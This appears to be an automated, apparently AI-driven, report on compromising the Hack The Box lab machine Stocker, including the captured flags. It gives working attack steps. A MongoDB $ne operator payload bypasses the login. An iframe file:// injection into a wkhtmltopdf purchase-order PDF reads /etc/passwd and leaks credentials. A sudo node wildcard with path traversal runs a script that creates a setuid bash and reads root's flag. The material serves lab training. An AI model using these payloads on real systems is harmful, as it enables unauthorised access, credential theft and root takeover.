# Stocker (HTB machine 523)

- **Difficulty** 43 (Easy), Linux
- **Started** 2026-11-27T10:28:49Z, IP `10.129.228.197`
- **ArTeX task** 124
- **User flag** `e167a538edd57b436709e4dc467d67b0` — accepted
- **Root flag** `6aa3456f6f08bc0eace6ad6250bc755f` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 81 blobs referencing `10.129.228.197`.
- ArTeX task `124`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — MongoDB operator injection in POST /login allows authentication bypass (finding #249, `nosql-injection-auth-bypass`)
  - **high** — Arbitrary local file read via HTML iframe injection in generated purchase-order PDF (wkhtmltopdf) (finding #250, `local-file-inclusion`)
  - **high** — sudo node wildcard (/usr/local/scripts/*.js) allows root code execution via path traversal (finding #251, `sudo-misconfiguration`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.228.197, vhost dev.stocker.htb (Node/Express app rooted at /var/www/dev, express listening on port 3000, reached through the front proxy). (finding #249)
- Endpoint/parameter: POST /login — request body fields username and password as JSON. (finding #249)
- Backend: MongoDB dev database via Mongoose; every authentication decision in the app flows through this one query. (finding #249)
- Additionally dependent: all endpoints gated by if (!req.session.user) — /stock, /api/products, /api/order, /api/po/:id. (finding #249)
- Asset: dev.stocker.htb vhost on 10.129.228.197:80 (nginx/1.18.0 → Express/Node; PDF metadata: Creator (Chromium), Producer (Skia/PDF m108)). (finding #250)
- Interface 1 (input sink): POST /api/order, field basket[].title (also basket[].price, basket[].amount are stored; only title is rendered as HTML in the observed template). (finding #250)
- Interface 2 (exfiltration): GET /api/po/:orderId → application/pdf, generated from pos/<orderId>.html written by fs.writeFileSync(htmlPath, formatHTML(order)) and converted by generatePDF(req.params.id). (finding #250)
- Affected component: formatHTML() / generatePDF() in /var/www/dev/pdf.js and their callers in /var/www/dev/index.js (version not exposed; source leaked through this same primitive). (finding #250)
- Precondition: any authenticated session (req.session.user), trivially satisfied by the separate NoSQL auth bypass (finding #249). (finding #250)
- Asset: 10.129.228.197 (stocker.htb, Ubuntu-based Linux host; asset id 1727). (finding #251)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #249 (high, `nosql-injection-auth-bypass`) — MongoDB operator injection in POST /login allows authentication bypass**
- **Attack path:** POST /login on the dev.stocker.htb vhost of 10.129.228.197 passes the parsed request body directly into a Mongoose query (User.findOne({ username, password })). Because express.json() is enabled, an unauthenticated attacker can submit JSON objects with MongoDB query operators ($ne, $regex, …) in the username/password fields; the operator matches the first user document and the server issues a valid session and redirects to /stock.
- **Reproduction / commands:** (1) Resolve the vhost: echo "10.129.228.197 stocker.htb dev.stocker.htb" >> /etc/hosts. (2) (Control) Confirm normal failure for bad credentials: curl -s --noproxy '*' -H 'Host: dev.stocker.htb' -o /dev/null -w '%{http_code} %{redirect_url}\n' -d 'username=admin&password=<redacted>' http://10.129.228.197/login → 302 … (3) Send the operator payload with a JSON content type and capture the cookie jar: → 302 http://10.129.228.197/stock (4) Confirm the session is authenticated by reading a gated endpoint: curl -s --noproxy '*' -H 'Host: dev.stocker.htb' -b jar.txt http://10.129.228.197/api/products → JSON array of 4 products (empty [] and no session cookie without step 3).

**Finding #250 (high, `local-file-inclusion`) — Arbitrary local file read via HTML iframe injection in generated purchase-order PDF (wkhtmltopdf)**
- **Attack path:** The purchase-order feature on dev.stocker.htb (10.129.228.197) renders attacker-controlled basket item titles into HTML and converts that HTML to PDF with a Chromium-based engine (wkhtmltopdf). Because the title is neither HTML-escaped nor sandboxed and the renderer can load local file URLs, a title containing <iframe src="file:///..."> causes the generated PDF returned by GET /api/po/<orderId> to embed the contents of any file readable by the application user — a confirmed arbitrary local file read that leaked plaintext MongoDB and SSH credentials.
- **Reproduction / commands:** (1) Obtain a session (NoSQL injection auth bypass — see finding #249; prerequisite only, not the defect reported here): curl -s --noproxy '*' -m 10 -H 'Host: dev.stocker.htb' -c jar.txt \ http://10.129.228.197/login -o /dev/null # 302 -> /stock, jar.txt holds connect.sid (2) Create an order whose item title is an iframe pointing at a local file: curl -s --noproxy '*' -H 'Host: dev.stocker.htb' -b jar.txt \ Response: {"success":true,"orderId":"6b095bf1702bee81f4233b29"} (3) Fetch the generated purchase-order PDF for that order: curl -s --noproxy '*' -H 'Host: dev.stocker.htb' -b jar.txt \ "http://10.129.228.197/api/po/6b095bf1702bee81f4233b29" -o po.pdf \ Response: 200 application/pdf 48217 (4) Extract the text layer of the PDF (the file content is drawn as page text; the small decoder in the PoC section reproduces the recorded output): python3 dec.py po.pdf | sed -n '15,25p' Expect the order summary followed by root:x:0:0:root:/root:/bin/bash … …

**Finding #251 (high, `sudo-misconfiguration`) — sudo node wildcard (/usr/local/scripts/*.js) allows root code execution via path traversal**
- **Attack path:** On stocker.htb (10.129.228.197) the local user angoose is allowed by sudoers to run (ALL) /usr/bin/node /usr/local/scripts/*.js as root. Because the wildcard argument is matched against the *string the user types* and is not anchored against directory traversal, a path such as /usr/local/scripts/../../../home/angoose/x.js matches the sudoers rule while resolving to a file in angoose's own home directory. Node then executes that attacker-controlled script as root, yielding a root shell and /root/root.txt (<hex omitted>). This finding is the final step of the box chain: NoSQL-injection login bypass → LFI in the PDF renderer leaking DB/SSH credentials (findings nosql-injection-auth-bypass …
- **Reproduction / commands:** (1) Confirm the sudo policy: printf '%s\n' '<angoose-password>' | sudo -S -l Expected: User angoose may run the following commands on stocker: / (ALL) /usr/bin/node /usr/local/scripts/*.js (2) Confirm the nominal target directory is not writable by the attacker: ls -ld /usr/local/scripts → drwxr-xr-x root root. (3) Drop the payload script in a directory the attacker controls (home): cat > /home/angoose/x.js <<'EOF' require('child_process').execSync('cp /bin/bash /tmp/rb; chmod 4755 /tmp/rb; cat /root/root.txt > /tmp/root.txt; chmod 644 /tmp/root.txt'); EOF (4) Invoke it through the sudoers wildcard using traversal so the typed path still matches /usr/local/scripts/*.js but resolves to the home-directory file: printf '%s\n' '<angoose-password>' | sudo -S /usr/bin/node /usr/local/scripts/../../../home/angoose/x.js

### Privilege escalation

- **Finding #251 (high) — sudo node wildcard (/usr/local/scripts/*.js) allows root code execution via path traversal:** On stocker.htb (10.129.228.197) the local user angoose is allowed by sudoers to run (ALL) /usr/bin/node /usr/local/scripts/*.js as root. Because the wildcard argument is matched against the *string the user types* and is not anchored against directory traversal, a path such as /usr/local/scripts/../../../home/angoose/x.js matches the sudoers rule while resolving to a file in angoose's own home directory. Node then executes that attacker-controlled script as root, yielding a …

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 523).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=124` has status `done`, completed `2026-11-27T10:34:20.762076+00:00`.
- Findings recorded for this task: 3 (finding IDs #249, #250, #251).
- Measured impact recorded in finding reports: #249: Executed live against 10.129.228.197 (Host: dev.stocker.htb): 3 of 6 login requests bypassed authentication (302 → /stock): {"username":{"$ne":null},"password":{"$ne":null}}, {"username":{"$ne":"x"},"password":{"$ne":"x"}}, {"username":{"$ne":""},"password":{"$ne":""}}. 3 of 6 … | #250: Files requested: 2; files successfully read: 2 (100%). Both were absolute paths (/etc/passwd, /var/www/dev/index.js) and both rendered verbatim into the returned PDF. Data obtained from /etc/passwd: <redacted> account entries, including …

### Source references

- Queue entry: `notes/queue.json` (id 523, slug `stocker-523`, state `solved`, retired `true`).
- Task record: `data/tasks/124/` (16 files; task name `HTB Stocker (10.129.228.197)`).
- Local ARTEX task DB findings: #249, #250, #251.
- Captured transcripts: `data/transcripts/conv-250.jsonl`, `data/transcripts/conv-251.jsonl`, `data/transcripts/conv-252.jsonl`, `data/transcripts/exp124-planner.jsonl`, `data/transcripts/exp124-worker-i1597.jsonl`, `data/transcripts/exp124-worker-i1605.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 81 blobs referencing `10.129.228.197`.
- Historical ARTEX run log: `.work/logs/box-523.log` (main checkout).
